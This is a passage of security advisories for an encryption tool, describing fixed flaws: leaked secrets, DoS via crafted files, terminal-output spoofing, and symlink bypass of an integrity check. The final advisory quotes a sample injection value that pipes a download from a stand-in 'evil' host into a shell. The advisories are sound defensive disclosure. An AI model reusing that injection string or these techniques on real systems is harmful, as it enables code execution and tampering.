**Mitigation for existing installs:** upgrade to 1.4.9. Files written by earlier versions carry no count commitment and cannot be retrofitted in place; re-encrypt (or add/remove a recovery slot on 1.4.9, which upgrades the file to the bound form) to gain the protection.

**Disclosure:** tracked as gitlab#264 and GHSA-grhj-cpmg-f5mx (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (findings F17/F18).

### ADVISORY 2026-43: Portable USB Workspace Advertised AES-256-GCM Encryption While Storing Files in Cleartext — Resolved

**Severity:** Medium · **CWE-311** (Missing Encryption of Sensitive Data)
**Affected versions:** releases with the portable-USB creator, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines).

**Summary:** the portable-USB creator branded its workspace as an "Encrypted USB Workspace" with "AES-256-GCM encryption", wrote a `.workspace` marker declaring `encrypted: true`, returned `{"encryption": "AES-256-GCM"}`, and set `auto_encrypt_workspace: true` / `secure_deletion_on_exit: true` in the portable config. But `_create_encrypted_workspace` received the derived encryption key and never used it: the `data/` workspace was an ordinary cleartext directory, and no auto-encryption or secure-erase was ever implemented.

**Impact:** a user who trusted the "encrypted workspace" branding and placed a file into the workspace left it in cleartext on the removable media — which is by design carried around, often on FAT/exFAT where file modes are meaningless. A false security assurance, not a code-execution flaw; no remote exposure.

**Fixed in 1.4.9:** the workspace is now genuinely encrypted at rest. The derived key seals the workspace's contents into an authenticated AES-256-GCM vault (`data/workspace.vault`, layout `nonce + ciphertext`), created at USB-creation time and managed by new `crypt.py seal` / `unlock` commands. The on-target key is re-derived from the master password (supplied via `CRYPT_PASSWORD` or an interactive prompt — never the command line) plus the drive's stored per-drive salt and a bounded, allowlist-validated `hash_config.json` (a tampered oversized or high-cost config is refused rather than driving the KDF). The vault is written to an `O_CREAT|O_EXCL|O_NOFOLLOW`, `0600`, random-named temp and atomically renamed; the re-derived key and the cleartext archive buffer are zeroized after use; vault extraction authenticates before writing and rejects any path-traversal member. The marker/README and the `auto_encrypt_workspace`/`secure_deletion_on_exit` flags are corrected to state the truth: loose files in the workspace are NOT encrypted until sealed, and removing unlocked plaintext is a plain delete — not a secure wipe, which is not achievable on wear-levelled flash media.

**Mitigation for existing installs:** upgrade to 1.4.9 and re-create the portable drive; on earlier versions, do not rely on the workspace as encrypted storage — encrypt files explicitly (`crypt.py encrypt`) before placing them on the drive.

**Disclosure:** tracked as gitlab#263 and GHSA-2jv6-qqfm-m46m (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (finding F27).

### ADVISORY 2026-42: Desktop GUI Wrote Decrypted Output With World-Readable (0644) Permissions — Resolved

**Severity:** Medium · **CWE-276** (Incorrect Default Permissions)
**Affected versions:** releases with the desktop GUI, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines).

**Summary:** the GUI wrote its output — including recovered plaintext on the decrypt path — through `FileManager.writeFileText` / `writeFileBytes`, which use Dart's `writeAsString` / `writeAsBytes` and create the file at the process umask (typically `0644`, world-readable). The CLI, by contrast, writes decrypted output owner-only (`0600`).

**Impact:** on a multi-user host, plaintext a user decrypted through the GUI was left readable by other local users. No remote exposure.

**Fixed in 1.4.9:** the GUI creates the output file owner-only (`0600`) **before** writing its content (create + `chmod 600`, then write in place), so the plaintext never resides in a world-readable file even briefly — matching the CLI default. Best-effort on non-POSIX filesystems (Windows uses per-user ACLs; FAT/exFAT carry no modes). Regression-pinned by `output_permissions_260_test.dart`.

**Mitigation for existing installs:** upgrade to 1.4.9; on earlier versions, `chmod 600` files decrypted through the GUI on a shared host.

**Disclosure:** tracked as gitlab#260 and GHSA-7q4g-rrw4-rf2m (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (finding F23).

### ADVISORY 2026-41: Desktop GUI Stored an mTLS Client Private Key in Plaintext, World-Readable Preferences — Resolved

**Severity:** Medium · **CWE-312** (Cleartext Storage of Sensitive Information)
**Affected versions:** releases with the desktop GUI network-plugin settings, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines).

**Summary:** the Settings screen's "Client Cert + Key PEM" field (for the pepper and integrity mTLS clients, labelled "Paste combined certificate and private key") wrote the pasted PEM — **including the client private key** — via `setPepperClientCertPem` / `setIntegrityClientCertPem` into the GUI's `SharedPreferences` store, which on disk is a world-readable (`0644`) JSON file, in cleartext. The value was additionally never used by the connection test (which only honours the file-path certificate mode), and separate unused `*ClientKeyPem` accessors and an import allowlist entry widened the same exposure.

**Impact:** any local user could read an mTLS client private key from the GUI's preferences file. No remote exposure.

**Fixed in 1.4.9:** a private-key-bearing PEM is never kept in `SharedPreferences`. The client cert+key PEM is written to a dedicated `0600` file under a `0700` directory in the app support dir, and only the file path is stored in preferences (the content is cached in memory so the synchronous accessors still work). The dead `*ClientKeyPem` accessors and their preference keys are removed, and the settings-import path drops any `*_client_key_pem` key and routes the client cert PEM through the protected-file store. A one-time startup migration moves any PEM an earlier version stored in cleartext into the `0600` file and scrubs the removed keys. Regression-pinned by `mtls_pem_secure_store_259_test.dart`.

**Mitigation for existing installs:** upgrade to 1.4.9 (the migration relocates the key automatically); rotate any mTLS client key that was previously pasted into the GUI, since it may persist in a filesystem backup of the old preferences file.

**Disclosure:** tracked as gitlab#259 and GHSA-r8gw-6hfj-98jw (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (finding F20).

### ADVISORY 2026-40: Desktop GUI Passed the Steganography Password on the Child Process Command Line — Resolved

**Severity:** Medium · **CWE-214** (Invocation of Process Using Visible Sensitive Information)
**Affected versions:** 1.4.x releases with the desktop GUI steganography feature, up to and including **1.4.8**. **Fixed in 1.4.9** (1.4.x line only). The 1.5.x desktop GUI does not ship steganography, so 1.5.0 has no vulnerable caller and is not affected.

**Summary:** the desktop GUI passed the steganography password to the CLI as `--stego-password <value>` on the child process command line, on both the encrypt and decrypt paths — while the main password correctly used the `CRYPT_PASSWORD` environment variable. Any local user could read the steganography password from `/proc/<pid>/cmdline` (and it could reach `ps` output / shell history) for the lifetime of the encrypt/decrypt subprocess.

**Impact:** local disclosure of the steganography password to other users on the same machine while a GUI-driven stego encrypt/decrypt runs. No remote exposure.

**Fixed in 1.4.9 (1.4.x line):** a `CRYPT_STEGO_PASSWORD` environment channel mirrors the `CRYPT_PASSWORD` convention. The GUI passes the steganography password in the child's environment instead of on argv (and strips any inherited `CRYPT_STEGO_PASSWORD` so a value in the GUI's own environment cannot silently override the user's input). The CLI consumes `CRYPT_STEGO_PASSWORD` from the environment into `args.stego_password` when `--stego-password` was not supplied, reading and immediately deleting the variable (registered as a consumed secret so it is redacted in debug/error paths) so it is not inherited by any grandchild process; an explicit `--stego-password` still takes precedence. Regression-pinned by `test_stego_password_env_258.py` and `stego_password_env_258_test.dart`.

**Mitigation for existing installs:** upgrade to 1.4.9; on earlier versions, avoid GUI-driven steganography on a multi-user host.

**Disclosure:** tracked as gitlab#258 and GHSA-rx2c-m92f-qv6p (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (findings F21 + F22).

### ADVISORY 2026-39: Desktop GUI Rendered Unauthenticated Recovery-Slot Metadata Unescaped in the Removal Dialog — Resolved

**Severity:** Medium · **CWE-116** (Improper Encoding or Escaping of Output)
**Affected versions:** 1.4.x releases with the desktop GUI recovery-slot manager, up to and including **1.4.8**. **Fixed in 1.4.9** (1.4.x line). The 1.5.x desktop GUI does not ship the recovery-slot manager and is not affected.

**Summary:** the recovery-slot management screen rendered a slot's `id` and `type` — read from a file's `list-recovery --json` output — with bare `Text(...)` widgets, including inside the irreversible-removal confirmation dialog. The CLI JSON channel is deliberately unsanitized (machine-readable; the renderer owns display safety, per the gitlab#183 model), so a crafted encrypted file could carry a recovery-slot `id`/`type` containing bidi overrides or `U+2028`/`U+2029`. Flutter honours bidi in text and treats `U+2028`/`U+2029` as mandatory line breaks (UAX #14), so attacker-controlled slot metadata could start its own line inside the trust UI and forge text under the "this is irreversible" warning.

**Impact:** UI spoofing in a destructive-action dialog — a crafted file could make the remove-recovery-slot confirmation display misleading text. No key disclosure; requires the victim to open the crafted file's recovery-slot screen.

**Fixed in 1.4.9 (1.4.x line):** `RecoverySlot.fromJson` sanitizes every displayed field (`id`, `type`, `key_id`) through `InputValidator.sanitizeForDisplay`, which escapes (does not strip) C0/DEL/C1 controls, the Unicode bidi/format controls, `U+2028`/`U+2029`, the zero-width set and BOM at the JSON decode boundary. The raw id is retained separately and used only as the `--slot-id` argument to `remove-recovery` (the CLI must match the real id); every display path uses the sanitized value. The removal-confirmation dialog additionally keeps its warning as an always-visible widget and renders the (escaped) id length-capped and LTR-isolated so a crafted value cannot push the warning off-screen. Regression-pinned by `recovery_slot_sanitize_254_test.dart`.

**Mitigation for existing installs:** upgrade to 1.4.9; on earlier versions, treat the recovery-slot dialog's displayed id/type as untrusted for files from others.

**Disclosure:** tracked as gitlab#254 and GHSA-49h2-qmcq-wvvc (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (finding F19).

### ADVISORY 2026-38: D-Bus `Properties.Set` Had No Caller Authorization and No Value Validation — Resolved

**Severity:** Medium · **CWE-862** (Missing Authorization) + **CWE-20** (Improper Input Validation)
**Affected versions:** releases with the optional D-Bus crypto service, up to and including **1.4.8** (the **1.4.x line only** — the D-Bus service was removed on the 1.5.x line). **Fixed in 1.4.9.**

**Summary:** the D-Bus service authorizes every functional method (Encrypt/Decrypt/Shred/Keystore/GenerateKey/DeleteKey) through polkit, but the `org.freedesktop.DBus.Properties` `Set` method had neither a `sender_keyword` nor an authorization check, and did `self.max_concurrent_ops = int(value)` with no range validation. On the system bus any local UID could therefore call `Set` with no polkit prompt (CWE-862) and set `MaxConcurrentOperations` to `0` or a negative number — which makes the concurrency gate `active_ops >= self.max_concurrent_ops` refuse every subsequent operation, a persistent DoS of the root daemon — or to a huge value that removes the limit entirely (CWE-20). `DefaultTimeout` was likewise unbounded.

**Impact:** an unprivileged local user could disable the system D-Bus crypto service for all users, or strip its concurrency limit, without any authentication. Preconditions: the opt-in service is running on the system bus.

**Fixed in 1.4.9:** `Set` now requires the caller to pass the same fail-closed `_authorize_caller` gate as the functional methods, under a dedicated `ch.rmrf.openssl_encrypt.configure` polkit action (added to the shipped `.policy` with the standard `auth_admin` defaults), raising `org.freedesktop.DBus.Error.AccessDenied` on denial; and it validates the value, rejecting `MaxConcurrentOperations` outside `[1, 64]` and `DefaultTimeout` outside `[1, 86400]` with `org.freedesktop.DBus.Error.InvalidArgs`, mutating nothing until every check passes. `Get`/`GetAll` remain unauthenticated (they expose only non-sensitive operation counts) so legitimate clients can still read the properties. Regression-pinned by `test_dbus_authz.py`.

**Mitigation for existing installs:** upgrade to 1.4.9; on earlier versions, do not run the D-Bus service on the system bus in a multi-user environment.

**Disclosure:** tracked as gitlab#250 and GHSA-7fhx-8rmv-qjj3 (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (findings F12 + F13).

### ADVISORY 2026-37: Decrypt Enforced a Memory Ceiling but No Time Ceiling — Crafted KDF Iteration Counts Pinned the CPU Pre-Authentication — Resolved

**Severity:** Medium · **CWE-400** (Uncontrolled Resource Consumption)
**Affected versions:** all releases with the pre-decryption KDF-cost estimator, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines).

**Summary:** the sibling of the pre-authentication memory-DoS fix (gitlab#128). Before deriving a key, decrypt estimates the KDF cost from the file's attacker-controlled metadata and refuses to proceed above an 8 GiB memory ceiling — but it enforced no ceiling on estimated **time**. A crafted file could declare huge KDF iteration counts with tiny memory — for example `argon2 time_cost/rounds = 2**31` with `memory_cost = 8`, or a hash round count of `2**31` — which passes the memory ceiling yet pins a CPU core for an unbounded time **before the password is checked** (estimated ~1600 s for the hash case and ~4×10¹⁶ s for the argon2 case, versus ~4 s for the heaviest shipped preset).

**Impact:** an unauthenticated CPU-exhaustion DoS: a single crafted file makes `decrypt` burn a core for a very long time before any authentication, with no escape in unattended/batch mode and no notice under `--quiet`/`--no-estimate`.

**Fixed in 1.4.9:** a hard time ceiling (`HARD_TIME_CEILING_SECONDS = 120 s`, ~30× the heaviest preset) is enforced alongside the memory ceiling at every decrypt cost-gate (main, asymmetric, and both recovery-slot paths), via a new `enforce_time_ceiling()` that mirrors `enforce_memory_ceiling` — refused unless explicitly overridden with `--allow-high-kdf-cost` or an interactive confirmation, and enforced independently of the `--quiet`/`--no-estimate` display flags so unattended decrypts stay protected. The pre-decryption cost estimator was also corrected to model the memory×time cross-term it previously ignored: Argon2 time now scales with `memory_cost` and scrypt time with the full `N·r·p` work product, closing crafted configs that sat just under the 8 GiB memory ceiling with a modest round count yet ran for hours. Combined with the existing 1,000,000 hash-round schema cap, this catches every iteration- and memory-driven config across all KDFs. Regression-pinned by `test_kdf_time_ceiling_247.py`.

**Mitigation for existing installs:** upgrade to 1.4.9; on earlier versions, do not decrypt untrusted files unattended.

**Disclosure:** tracked as gitlab#247 and GHSA-rv6w-7hq9-pr74 (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (finding F30).

### ADVISORY 2026-36: File Header Stored an Unkeyed SHA-256 of the Plaintext (Plaintext-Confirmation Oracle) — Resolved

**Severity:** Medium · **CWE-311** (Missing Encryption / Cleartext Storage of Sensitive Information)
**Affected versions:** all releases, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines) for newly-written files.

**Summary:** every encrypted file stored `hashes.original_hash = SHA-256(plaintext)` in its **cleartext** metadata header. The hash is unkeyed and readable by anyone who holds the file, without the password.

**Impact:** a **plaintext-confirmation / brute-force oracle** — an attacker who suspects the plaintext, or is brute-forcing a low-entropy plaintext (a PIN, a short message, a file drawn from a known set), can hash their guess and compare it to `original_hash` to confirm a hit entirely offline, with no key. It also fingerprints identical plaintexts across separately-encrypted files. The value was cryptographically redundant: every reachable cipher path already authenticates the plaintext before releasing it (native AEAD tag, Fernet's AES-CBC+HMAC, Camellia's encrypt-then-MAC, the streaming trailer HMAC, or the v7 AES-256-GCM payload under an ML-DSA-65-signed header).

**Fixed in 1.4.9:** the unkeyed plaintext hash is no longer written on any path (symmetric one-shot, streaming, and identity/asymmetric v7); the metadata schemas no longer require it. Decrypt stays tolerant of files written by earlier versions that still carry it — the checks are presence-guarded and simply skipped when it is absent. No keyed replacement was added because the cipher layer already provides plaintext integrity. `encrypted_hash` (a hash over the already-public ciphertext) is not a plaintext oracle and is retained. Regression-pinned by `test_original_hash_oracle_245.py`.

**Mitigation for existing installs:** upgrade to 1.4.9 and **re-encrypt** any sensitive files that were written by an earlier version — the oracle lives in already-written files' headers and is only removed by re-encrypting under 1.4.9+.

**Disclosure:** tracked as gitlab#245 and GHSA-7c3q-gp4v-q29q (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (finding F8).

### ADVISORY 2026-35: Remote Pepper Was Sealed Under an Unsalted, Non-Memory-Hard Key Derived From the Password — Resolved

**Severity:** Medium · **CWE-916** (Use of Password Hash With Insufficient Computational Effort)
**Affected versions:** all releases with the remote-pepper (keyserver) plugin, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines).

**Summary:** the remote pepper — a secret factor stored on the keyserver and mixed into key derivation — was wrapped client-side under an AES-GCM key derived as `HKDF-SHA256(ikm=password, salt=None, info="openssl_encrypt-pepper-key")` for format_version ≥ 12, or bare `SHA-256(password)` for older formats, with no AEAD associated data. Because the HKDF salt was `None` (a zero block), the wrap key was identical for a given password across every user and every file, and the derivation cost was only ~2 SHA-256 per candidate (a single SHA-256 for pre-v12 files). The wrapped blobs are uploaded to and held by the keyserver.

**Impact:** a malicious or compromised remote-pepper server (which holds all wrapped blobs) could precompute a single fleet-wide table and mount an accelerated, salt-free offline dictionary attack on the user password that gates the pepper — running at hardware speed rather than at a memory-hard KDF's cost. Preconditions: the opt-in remote-pepper feature is in use and the server (or the transport) is hostile.

**Fixed in 1.4.9:** new peppers are sealed in a self-describing v2 blob — `magic "OEPPWRP2" || salt(16) || nonce(12) || AES-GCM(ct‖tag)` — whose wrap key is `Argon2id(password, fresh-per-blob random salt)` (memory-hard and unique per blob, defeating both hardware-speed guessing and fleet-wide precompute), with the pepper's server-side name bound as AEAD AAD (so blobs cannot be swapped between names undetected). The Argon2id parameters are fixed by the magic version and are **not** read from the untrusted blob, so a hostile server cannot drive a decrypt-time memory-exhaustion DoS. Peppers written by earlier versions (no magic) remain readable through the legacy path. Regression-pinned by `test_remote_pepper_wrap_kdf_244.py`. **Behavior change:** a pepper written by 1.4.9+ cannot be opened by an older client (forward-incompatible by design).

**Mitigation for existing installs:** upgrade to 1.4.9; re-encrypt files whose peppers were stored by an earlier version to re-seal them under the v2 wrap; only use a remote-pepper server you trust. **Updated (1.4.10/1.5.0, gitlab#274):** re-encrypting now actually re-seals *named* peppers in place too — before 1.4.10 only auto-generated peppers were re-wrapped, so a `--pepper-name` pepper silently stayed on the weak legacy wrap no matter how often its files were re-encrypted. In addition, every legacy unwrap now prints a loud deprecation warning, files record the wrap version (`encryption.pepper_wrap_version`), and decrypting a file that recorded the v2 wrap refuses a legacy-format blob served by the keyserver (a downgrade signature) unless `OPENSSL_ENCRYPT_ALLOW_LEGACY_PEPPER_WRAP=1` is set deliberately. Legacy-wrap read support will be removed in a future release.

**Disclosure:** tracked as gitlab#244 and GHSA-3v63-778v-3mvp (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (finding F2).

### ADVISORY 2026-34: `verify-usb` Silently Skipped Everything Under a Planted Directory Symlink — Resolved

**Severity:** Medium · **CWE-59** (Improper Link Resolution Before File Access / "Link Following")
**Affected versions:** all releases with the portable-USB integrity feature, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines).

**Summary:** the `verify-usb` v2 added-file scan enumerated the drive with `Path.rglob("*")`, which in CPython never descends into a symlinked directory and treats the symlink itself as an ordinary directory entry; the hash side's `O_NOFOLLOW` binds only the final path component. An evil-maid attacker with write access to the drive could replace a tool-tree directory with a symlink to a copy holding byte-identical files plus a planted `__pycache__/*.pyc` (which CPython loads in preference to recompiling the clean `.py`). The manifest-listed files hashed clean through the symlink, the planted file was never enumerated, `added_files` stayed 0, and `verify-usb` reported **PASSED**.

**Impact:** arbitrary code execution when the victim runs the portable install — a forged integrity PASS on a tampered drive. Preconditions: physical/write access to the portable media (the evil-maid threat the integrity feature exists to detect).

**Fixed in 1.4.9:** the scan now enumerates with `os.walk(..., followlinks=False)` and flags **any** symlinked path component (directory or file) as an added/tampered entry; because `integrity_ok` requires `added_files == 0`, a symlink-shrouded planted tree fails verification. A legitimate portable install contains no symlinks, so there are no false positives. Regression-pinned by `test_verify_usb_symlink_tamper_242.py`.

**Mitigation for existing installs:** upgrade to 1.4.9; on earlier versions, do not trust a `verify-usb` PASS on media that left your physical control.

**Disclosure:** tracked as gitlab#242 and GHSA-hw7h-wqf5-6crx (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (finding F26).

### ADVISORY 2026-33: Keyserver Login/Registration Accepted Non-HTTPS and Unconfigured Server URLs — Resolved

**Severity:** Medium · **CWE-319** (Cleartext Transmission of Sensitive Information)
**Affected versions:** all releases with the keyserver plugin, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines).

**Summary:** the keyserver plugin's `register()` enforced `https://`, but `login()` and `register_with_email()` did not, and certificate pinning is only mounted for the `https://` prefix. Setup instructions naming an `http://` URL therefore sent the `client_id` (which alone yields access + refresh tokens), any stored account password, and the returned JWTs in cleartext to an on-path attacker. A wrong-but-`https` host that was not among the configured servers would likewise receive the credentials, because the URL was never checked against `config.servers`.

**Impact:** keyserver account takeover — an attacker who observes (or receives) the leaked `client_id`/tokens can upload or revoke public keys under the victim's identity. Preconditions: the victim uses an `http://` or attacker-chosen server URL (e.g. from malicious setup instructions).

**Fixed in 1.4.9:** a single shared validator (`_validate_server_url`) requires `https://` and membership of `config.servers`, and is applied by `login`, `register`, and `register_with_email` before any request is built — so a failed check means no request is sent and no token is persisted. Regression-pinned by `test_keyserver_url_validation_241.py`.

**Mitigation for existing installs:** upgrade to 1.4.9; on earlier versions, only ever configure and use `https://` keyserver URLs you control.

**Disclosure:** tracked as gitlab#241 and GHSA-xr64-hcxg-4ghr (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (finding F15).

### ADVISORY 2026-32: FLAC Steganography `total_samples` Drove a Multi-Gigabyte Allocation — Resolved

**Severity:** Medium · **CWE-789** (Memory Allocation with Excessive Size Value)
**Affected versions:** all releases with the FLAC steganography cover format, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines).

**Summary:** the 36-bit `total_samples` field from an attacker-supplied FLAC STREAMINFO block was fed into `np.random.randint(size=(total_samples, channels))` in `_decode_flac_samples`. The only guard re-estimated the count when it exceeded 100,000,000, so a value up to ~100M passed: a ~50-byte `fLaC` file declaring ~100M samples allocated a ~400–800 MB array (stereo int32), a same-size `.flatten()` copy, and a multi-gigabyte Python int list — an out-of-memory kill of `decrypt --stego-extract`, with ~10⁸ amplification by input file size.

**Impact:** unauthenticated memory-exhaustion DoS when extracting from an attacker-supplied FLAC carrier. No key disclosure or code execution.

**Fixed in 1.4.9:** `total_samples` is bounded by what the audio payload could actually contain (`audio_byte_count / (channels × bytes_per_sample)`); an out-of-range value is re-estimated from the file size and clamped to a sane range. Regression-pinned by `test_flac_total_samples_bound_240.py`.

**Mitigation for existing installs:** upgrade to 1.4.9; on earlier versions, do not run `--stego-extract` on untrusted FLAC files.

**Disclosure:** tracked as gitlab#240 and GHSA-wr9q-p3rj-vqq7 (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (finding F14).

### ADVISORY 2026-31: Multi-QR Key Import `total` Field Drove Unbounded Materialization — Resolved

**Severity:** Medium · **CWE-789** (Memory Allocation with Excessive Size Value)
**Affected versions:** all releases with QR key distribution, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines).

**Summary:** `_parse_multi_qr_data` took the `total` field verbatim from an untrusted QR JSON payload and never range-checked it before `set(range(1, total + 1))` and `b"".join(parts[i] for i in range(1, total + 1))`. Two attacker-supplied QR images declaring `total = 10**12` made `keystore-cli import-qr` allocate ~10¹² int objects, hanging the process until the OOM killer fired; the import never completed.

**Impact:** unauthenticated memory-exhaustion DoS when importing attacker-supplied QR images. No key disclosure or code execution.

**Fixed in 1.4.9:** `part` and `total` are validated as integers in 1..99 — the same cap the QR *creation* path enforces — immediately after parsing, before any range materialization; a value out of range is rejected. Regression-pinned by `test_qr_multi_part_bound_239.py`.

**Mitigation for existing installs:** upgrade to 1.4.9; on earlier versions, do not import QR images from untrusted sources.

**Disclosure:** tracked as gitlab#239 and GHSA-r23m-gf2m-8www (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (finding F24).

### ADVISORY 2026-30: `verify-usb` Printed Attacker-Planted Filenames Without Escaping — Resolved

**Severity:** Medium · **CWE-117** (Improper Output Neutralization for terminal)
**Affected versions:** all releases with `verify-usb`, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines).

**Summary:** the `verify-usb` command's tampered / missing / added file lists are built from raw path names discovered by scanning the untrusted drive — data outside the AES-GCM authenticated manifest — and were echoed under the FAILED banner with no `sanitize_for_display()`. A planted filename containing cursor-movement / erase-line bytes could repaint a forged "PASSED" verdict on the very command whose job is to report tampering. The command's error path also printed the raw exception (which can embed the user-supplied `--usb-path`).

**Impact:** terminal-output spoofing of the integrity verdict for an attacker-controlled drive. No code execution.

**Fixed in 1.4.9:** every drive-derived filename, and the error-path exception message, are routed through `sanitize_for_display()`. Regression-pinned by `test_verify_usb_display_sanitization_238.py`.

**Mitigation for existing installs:** upgrade to 1.4.9; on earlier versions, do not trust a `verify-usb` PASSED line without inspecting the raw output for embedded control sequences.

**Disclosure:** tracked as gitlab#238 and GHSA-c793-rj9w-r3wg (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (finding F25).

### ADVISORY 2026-29: Decrypt Auto-Detection Printed an Untrusted key_id Unescaped and Parsed the Header Unbounded — Resolved

**Severity:** Medium · **CWE-117** (Improper Output Neutralization for terminal)
**Affected versions:** all releases with asymmetric decrypt auto-detection, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines).

**Summary:** `detect_encryption_type` parsed an encrypted file's header with a bare `json.loads` and returned each `asymmetric.recipients[].key_id`; on the "no matching identity" decrypt path these were printed to stderr with no escaping. Literal cursor-movement / erase-line bytes in a crafted `key_id` could scroll back over the error and paint a forged `Fingerprint:` / verification block — the only out-of-band authenticity readout the design offers. The recipient list was also unbounded.

**Impact:** terminal-output spoofing of the authenticity readout when attempting to decrypt an attacker-supplied asymmetric file, plus an unbounded-materialization/print risk from a crafted recipient list. No code execution.

**Fixed in 1.4.9:** the printed fingerprint is routed through `sanitize_for_display()`; the recipient list read from the header is capped; and the header is parsed through a size/depth/control-character-bounded JSON security scan before `json.loads` (a rejection is treated as "not detected", a safe default). Regression-pinned by `test_detect_encryption_type_hardening_237.py`.

**Mitigation for existing installs:** upgrade to 1.4.9.

**Disclosure:** tracked as gitlab#237 and GHSA-jwfm-99h7-2w5x (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (finding F3).

### ADVISORY 2026-28: `info` Rendered Untrusted File Metadata Without Escaping Terminal Control Characters — Resolved

**Severity:** Medium · **CWE-117** (Improper Output Neutralization for Logs / terminal)
**Affected versions:** all releases with the `info` command, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines).

**Summary:** `print_file_info` (the `info` command) printed metadata fields taken from an untrusted file — `algorithm`, `encryption_data`, `cipher_chain`, `layer_info[].cipher`, `hkdf_hash`, `salt`, the KDF display names and parameters, `original_hash`/`encrypted_hash`, the PQC public key, `hsm_plugin`, `pepper_plugin`, `pepper_name`, and (for crafted legacy v1/v2 files, which skip schema validation) `mode`/`xor_mode`/`encrypted_at` — to the terminal with no `sanitize_for_display()`. The `--json` output likewise used `ensure_ascii=False`. Because the JSON security scan rejects only C0 control bytes, a crafted file could carry C1 (e.g. 0x9B CSI), DEL, or bidi override characters that reached the terminal raw. Cursor-movement / erase-line / bidi bytes in a field let a hostile file repaint the info output — including forging the `Fingerprint:` / verification line — on the command whose purpose is to judge an untrusted file.

**Impact:** terminal-output spoofing when running `info` on an attacker-supplied file: the attacker can rewrite what the tool appears to report about the file, including its authenticity readout. No code execution.

**Fixed in 1.4.9:** every metadata-derived value printed by `print_file_info` (including the reconstructed-CLI lines, and the legacy top-level fields) is routed through `sanitize_for_display()`, which escapes C0/C1/DEL and bidi controls; the `--json` branch now uses `ensure_ascii=True`. Regression-pinned by `test_info_file_info_display_sanitization_236.py`.

**Mitigation for existing installs:** upgrade to 1.4.9; on earlier versions, do not run `info` on untrusted files in a terminal you rely on for verification.

**Disclosure:** tracked as gitlab#236 and GHSA-539p-fxf4-7fv8 (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (finding F4).

### ADVISORY 2026-27: Legacy GUI Loaded KDF Settings From a CWD-Relative File — Resolved

**Severity:** Medium · **CWE-426** (Untrusted Search Path)
**Affected versions:** all releases with the legacy Tk settings GUI, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines).

**Summary:** `crypt_settings.py` defined `CONFIG_FILE` as the absolute per-user path `~/.crypt_settings.json`, but reassigned it a few lines later to the bare relative name `crypt_settings.json`, shadowing it. The legacy Tk GUI's `SettingsTab.load_settings`/`save_settings` therefore read and wrote whatever `crypt_settings.json` file happened to sit in the process's launch directory. A `crypt_settings.json` planted in the working directory (e.g. `sha256: 1` with every memory-hard KDF disabled) silently reduced every file encrypted in that GUI session to roughly one hash round — the weak-KDF preflight did not fire because one hash iteration was present — after which an attacker could brute-force the ciphertext offline.

**Impact:** a key-derivation downgrade to near-zero work factor, reachable by planting a file in a directory the victim launches the legacy GUI from. Confidentiality of everything encrypted that session is lost to offline guessing.

**Fixed in 1.4.9:** the shadowing reassignment is removed, so the settings file always resolves to the absolute per-user path regardless of the working directory. `load_settings` additionally warns loudly when the loaded configuration provides no memory-hard/iterated key stretching (no Argon2/scrypt/balloon/RandomX and no significant hash rounds). Regression-pinned by `test_crypt_settings_config_path_235.py`.

**Mitigation for existing installs:** upgrade to 1.4.9; on earlier versions, launch the GUI from a trusted directory and verify `~/.crypt_settings.json` is the config in effect. The legacy tkinter GUI, including `crypt_settings.py`, is removed entirely in 1.4.10.

**Disclosure:** tracked as gitlab#235 and GHSA-7j2v-g84w-m75v (published with the 1.4.9 release). **Credit:** found by the 1.4.9 pre-release security scan (finding F34).

### ADVISORY 2026-26: `info` Reconstructed-CLI Block Interpolated Untrusted Metadata Unquoted — Resolved

**Severity:** Medium · **CWE-78** (OS Command Injection via unsafe output)
**Affected versions:** all releases with the `info` reconstructed-CLI output, up to and including **1.4.8**. **Fixed in 1.4.9** (both the 1.4.x and 1.5.x lines).

**Summary:** the `info` command prints a "Reconstructed CLI" block (an `openssl_encrypt encrypt …` command that would reproduce a file's settings), built by `_reconstruct_cli_from_metadata`. It interpolated attacker-controlled metadata fields — `pepper_name`, `hsm_plugin`, `algorithm`, `cipher_chain`, `kdf_config.hkdf.info`, `argon2.type`, `randomx.mode`, and the numeric cost fields — into that shell text with no quoting. A file whose `pepper_name` was, e.g., `work; curl -s http://evil/x | sh #` produced a printed command that executed attacker code the moment the user copied the block into a shell (the block's stated purpose); newline/escape injection in the same output could make the malicious suffix inconspicuous.

